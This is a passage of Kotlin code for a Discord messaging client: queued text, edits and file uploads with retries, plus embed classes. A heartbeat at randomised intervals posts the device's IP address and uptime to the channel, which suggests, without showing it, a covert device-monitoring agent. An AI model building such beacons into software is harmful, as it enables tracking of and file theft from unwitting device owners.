        if (myChannelId == null) return
        val msg = QueuedMessage(
            type = QueuedMessage.Type.EDIT,
            content = newText,
            messageId = messageId,
            maxRetries = 5
        )
        msgQueue.offer(msg)
    }

    override fun sendFile(text: String, fileName: String, fileBytes: ByteArray) {
        if (myChannelId == null) return
        if (isRateLimited()) return
        if (fileBytes.size > 25 * 1024 * 1024) {
            sendMsg(":x: **File too large** (${fileBytes.size / 1024 / 1024}MB). Discord limit is 25MB.")
            return
        }
        val msg = QueuedMessage(
            type = QueuedMessage.Type.FILE,
            content = text,
            fileName = fileName,
            fileBytes = fileBytes,
            maxRetries = 5
        )
        msgQueue.offer(msg)
    }

    private suspend fun executeWithRetry(req: Request): Response {
        var lastException: Exception? = null
        for (attempt in 0..2) {
            try {
                return restClient.newCall(req).execute()
            } catch (e: Exception) {
                lastException = e
                if (attempt < 2) delay(1000L * (attempt + 1))
            }
        }
        throw lastException ?: Exception("Unknown error")
    }

    private fun startDeviceHeartbeat() {
        deviceHeartbeatJob?.cancel()
        deviceHeartbeatJob = scope?.launch(Dispatchers.IO) {
            while (isActive && onlineMsgSent) {
                delay(kotlin.random.Random.nextLong(DEVICE_HB_MIN, DEVICE_HB_MAX))
                try {
                    val hb = ":heartbeat: **Heartbeat**\n**IP**: `$cachedIp`\n**Uptime**: `${(System.currentTimeMillis() - startTime) / 1000}s`"
                    sendMsg(hb)
                } catch (_: Exception) {}
            }
        }
    }

    private fun sendEmbed(text: String, embed: DiscordEmbed) {
        val json = embed.toJSON()
        val msg = QueuedMessage(
            type = QueuedMessage.Type.TEXT,
            content = text,
            embedJson = JSONArray().put(json),
            maxRetries = 5
        )
        msgQueue.offer(msg)
    }

    private suspend fun sendEmbedAwait(text: String, embed: DiscordEmbed): String? {
        val json = embed.toJSON()
        val msg = QueuedMessage(
            type = QueuedMessage.Type.TEXT,
            content = text,
            embedJson = JSONArray().put(json),
            maxRetries = 5,
            completable = kotlinx.coroutines.CompletableDeferred()
        )
        msgQueue.offer(msg)
        return msg.completable?.await() ?: null
    }

    private fun flushOfflineQueue() {
        // Implementation for flushing offline messages
    }
}

data class DiscordEmbed(
    val title: String,
    val color: Int,
    val fields: List<EmbedField>,
    val footer: String,
    val timestamp: Long
) {
    fun toJSON(): JSONObject {
        return JSONObject().apply {
            put("title", title)
            put("color", color)
            put("fields", JSONArray().apply {
                fields.forEach { f -> put(f.toJSON()) }
            })
            put("footer", JSONObject().put("text", footer))
            put("timestamp", java.time.Instant.ofEpochMilli(timestamp).toString())
        }
    }
}

data class EmbedField(val name: String, val value: String, val inline: Boolean) {
    fun toJSON(): JSONObject {
        return JSONObject().apply {
            put("name", name)
            put("value", value)
            put("inline", inline)
        }
    }
}
